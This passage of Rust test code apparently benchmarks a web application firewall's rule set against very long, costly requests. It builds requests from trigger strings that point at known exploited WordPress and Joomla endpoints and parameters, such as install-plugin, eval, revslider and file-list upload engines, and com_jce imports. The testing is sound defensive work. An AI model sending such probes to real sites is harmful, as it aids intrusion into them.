    let words: Vec<&str> = words.collect();
    let places: [(&str, &[&str]); 12] = [
        ("path", &["/", "/<a", "/\""]),
        ("Cookie", &["", "pys_landing_page=\"<a", "pys_landing_page=", "wordpress_logged_in_=1; ", "litespeed_hash"]),
        ("Referer", &["", "https://", "https://<a", "https://example.gr/wp-admin/"]),
        ("User-Agent", &["", "Mozilla/5.0 "]),
        ("Host", &[""]),
        ("Content-Type", &["", "multipart/form-data; boundary=", "multipart/form-data; "]),
        ("Accept", &[""]),
        ("Accept-Encoding", &[""]),
        ("Authorization", &["Basic ", ""]),
        ("X-HTTP-Method-Override", &[""]),
        ("Range", &["bytes="]),
        ("X-Any", &[""]),
    ];
    let slow = std::thread::scope(|t| {
        let one = |n: usize| {
            let (s, words, places) = (&s, &words, &places);
            t.spawn(move || {
                let mut slow = (0, String::new());
                for w in words.iter().skip(n).step_by(4) {
                    for (place, starts) in places {
                        for start in *starts {
                            let line = [start, &w.repeat(LONG / w.len())[..]].concat();
                            let header = *place != "path";
                            let path = if header { "/wp-admin/admin-ajax.php" } else { &line };
                            let copies = if header { 4 } else { 0 };
                            let headers = vec![(place.as_bytes(), line.as_bytes()); copies];
                            let q = Asked {
                                method: b"POST", uri: Some(path.as_bytes()), raw_uri: Some(path.as_bytes()), query: Some(b"add-to-cart=1&action=install-plugin&plugin=a"),
                                host: Some(if *place == "Host" { line.as_bytes() } else { b"example.gr" }),
                                cookie: Some(if *place == "Cookie" { line.as_bytes() } else { b"wordpress_logged_in_=1" }),
                                body: Some(b"a=1"), body_budget: 8192, headers: &headers, ..Asked::default()
                            };
                            // the faster of two: the machine may be busy
                            let time = || {
                                let from = std::time::Instant::now();
                                s.ask(&q);
                                from.elapsed().as_micros()
                            };
                            slow = slow.max((time().min(time()), format!("{place} {start:?} {w:?}")));
                        }
                    }
                }
                slow
            })
        };
        let each: Vec<_> = (0..4).map(one).collect();
        each.into_iter().map(|t| t.join().unwrap()).max().unwrap()
    });
    eprintln!("the slowest: {} us, {}", slow.0, slow.1);
    assert!(slow.0 < 250_000, "{slow:?}");
}

/// The dearest requests of these rules, with every other that CFM has on a request beside
/// them: 64 KB of path and query and 32 KB of body, made of what they look for behind what
/// has each of them run, are all answered, with a fifth of the budget left.
#[test]
fn the_budget() {
    let s = all_rules();
    // what each of them needs to run
    let all = "a=rocket_beacon&trp-edit-translation=1&action=rocket_beacon&action=trp_get_translations_regular&string_ids=&eval=___&sneeit_=&routestring=ajax/render/x&\
        revslider_show_image=&fusion_get_widget_markup=&mfunc=&username=&email=&jautoupdate=1&task=startExtract&gf_page=upload&gform_unique_id=&postman=&gravitysmtp=&add-to-cart=x&plugin=&\
        route=&nf_fu_upload&elementor_pro_forms_send_form&services=x&option=com_fabrik&callback=&public_=&utm=<&rest_route=/batch/v1&";
    let paths = ["/wp-admin/update.php", "/wp-content/plugins/a.php", "/api/index.php/", "/ajax/render/a&x=", "/admin-ajax.php/kirki-forgot-password", "/wp-json/batch/v1",
        // these with an upload in front
        "/rest/v1/guest-carts/a/items/xmlrpc.php/wp-login.php/admin-ajax.php/com_sppagebuilder/asset.upload/com_jce/profiles.import/simple-file-list/ee-file-engine.php/simple-file-list/ee-upload-engine.php/customer/address_file/upload/"];
    let types = [FORM, "multipart/form-data; boundary=x", "application/json", "multipart/form-data; boundary=", "application/xml+json"];
    let worst = std::thread::scope(|t| {
        let one = |n: usize| {
            let s = &s;
            t.spawn(move || {
                let (mut slow, mut dear) = ((0, String::new()), (0, String::new()));
                let facts = format!("enc=mp past=1 pm=1 glued=1{}", " F:a:-:-:text:1!past_eval".repeat(160));
                // the dearest JSON of the customizer's, in front of the words
                let dear_json = base64(format!("{{\"a\\\\\":{}}}", in_strings(format!("[{}1]", "1,".repeat(10_800)), 16, 0)).as_bytes());
                let dear_json = String::from_utf8(dear_json).unwrap();
                for (i, w) in WORDS.iter().enumerate().skip(n).step_by(4) {
                    for (j, ct) in types.iter().enumerate() {
                        for (login, query, json) in [(false, 60_000, false), (true, 60_000, false), (false, 0, false), (true, 0, false), (false, 60_000, true), (true, 60_000, true)] {
                            if json && j > 1 {
                                continue;
                            }
                            let path = [paths[(i + j) % paths.len()].to_string(), w.repeat(if query == 0 { 60_000 / w.len() } else { 0 })].concat();
                            let query = [all, &w.repeat(query / w.len())].concat();
                            let raw = format!("/<a{path}");
                            let part = "--x\nContent-Disposition: form-data; name=action\n\nrocket_beacon\n--x\nContent-Disposition: form-data; name=results\n\n";
                            let head = match j {
                                0 if json => format!("{all}p=customizer&customizer={dear_json}&"),
                                1 if json => format!("--x\nContent-Disposition: form-data; name=customizer\n\n{dear_json}\n{part}"),
                                2 => "[".into(),
                                _ => if ct.starts_with("multi") { part } else { all }.to_string(),
                            };
                            let body = [&head, &w.repeat((32_768 - head.len()) / w.len())[..]].concat();
                            let referer = format!("https://{}", w.repeat(8_000 / w.len()));
                            let cookie = format!("{}pys_landing_page=\"<a{}", if login { "wordpress_logged_in_=1;" } else { "" }, w.repeat(8_000 / w.len()));
                            let headers: [(&[u8], &[u8]); 5] = [
                                (b"Content-Type", ct.as_bytes()), (b"Referer", referer.as_bytes()), (b"User-Agent", referer.as_bytes()), (b"Cookie", cookie.as_bytes()), (b"X-HTTP-Method-Override", b"post"),
                            ];
                            for method in ["POST", "GET"] {
                                let q = Asked {
                                    method: method.as_bytes(), uri: Some(path.as_bytes()), raw_uri: Some(raw.as_bytes()), query: Some(query.as_bytes()), host: Some(b"example.gr"),
                                    cookie: Some(cookie.as_bytes()), body: Some(body.as_bytes()), body_budget: 32_768, headers: &headers,
                                    client: Some(b"172.70.1.1"), peer: Some(b"172.70.1.1"), proxy: true, facts: Some(facts.as_bytes()), ..Asked::default()
                                };
                                let from = std::time::Instant::now();
                                let a = s.ask(&q);
                                let took = from.elapsed().as_micros();
                                let what = || format!("{w:?} {ct} {method} {path:.30} login {login} json {json} query {}", query.len());
                                assert!(a.unread.is_empty() && a.faults.is_empty(), "{}: {a:?}", what());
                                if took > slow.0 {
                                    slow = (took, what());
                                }
                                let done = |b: usize| s.ask_within(&q, b << 16).unread.is_empty();
                                let (mut no, mut yes) = (dear.0, cfm_waf::request::BUDGET >> 16);
                                if done(no) {
                                    continue;
                                }
                                while yes - no > 1 {
                                    let mid = (no + yes) / 2;
                                    if done(mid) { yes = mid } else { no = mid }
                                }
                                dear = (yes, what());
                            }
                        }
                    }
                }
                (slow, dear)
            })
        };
        let each: Vec<_> = (0..4).map(one).collect();
        each.into_iter().map(|t| t.join().unwrap()).reduce(|a, b| (a.0.max(b.0), a.1.max(b.1))).unwrap()
    });
    let (slow, dear) = worst;
    eprintln!("the slowest: {} us, {}; the dearest: {}, {}", slow.0, slow.1, dear.0 << 16, dear.1);
    assert!(dear.0 << 16 <= cfm_waf::request::BUDGET / 5 * 4, "{dear:?}");
}
